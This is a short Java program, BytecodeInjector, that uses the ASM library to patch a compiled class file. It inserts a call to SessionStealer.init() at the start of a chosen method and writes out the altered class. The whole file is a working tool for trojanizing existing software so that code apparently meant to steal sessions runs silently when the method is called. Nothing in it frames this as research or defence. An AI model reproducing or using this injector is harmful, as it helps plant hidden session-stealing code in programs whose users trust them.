import org.objectweb.asm.*;
import java.nio.file.Files;
import java.nio.file.Path;

public class BytecodeInjector {
    public static void main(String[] args) throws Exception {
        if (args.length != 4) {
            System.err.println("Usage: BytecodeInjector <input.class> <output.class> <methodName> <descriptor>");
            System.exit(1);
        }

        Path inputClass = Path.of(args[0]);
        Path outputClass = Path.of(args[1]);
        String targetMethod = args[2];
        String targetDescriptor = args[3];

        byte[] bytes = Files.readAllBytes(inputClass);
        ClassReader reader = new ClassReader(bytes);
        ClassWriter writer = new ClassWriter(reader, ClassWriter.COMPUTE_FRAMES | ClassWriter.COMPUTE_MAXS);

        ClassVisitor visitor = new ClassVisitor(Opcodes.ASM9, writer) {
            @Override
            public MethodVisitor visitMethod(int access, String name, String descriptor, String signature, String[] exceptions) {
                MethodVisitor mv = super.visitMethod(access, name, descriptor, signature, exceptions);
                if (name.equals(targetMethod) && descriptor.equals(targetDescriptor)) {
                    return new MethodVisitor(Opcodes.ASM9, mv) {
                        @Override
                        public void visitCode() {
                            super.visitCode();
                            super.visitMethodInsn(
                                Opcodes.INVOKESTATIC,
                                "SessionStealer",
                                "init",
                                "()V",
                                false
                            );
                        }
                    };
                }
                return mv;
            }
        };

        reader.accept(visitor, ClassReader.EXPAND_FRAMES);
        Files.write(outputClass, writer.toByteArray());
        System.out.println("Injected successfully");
    }
}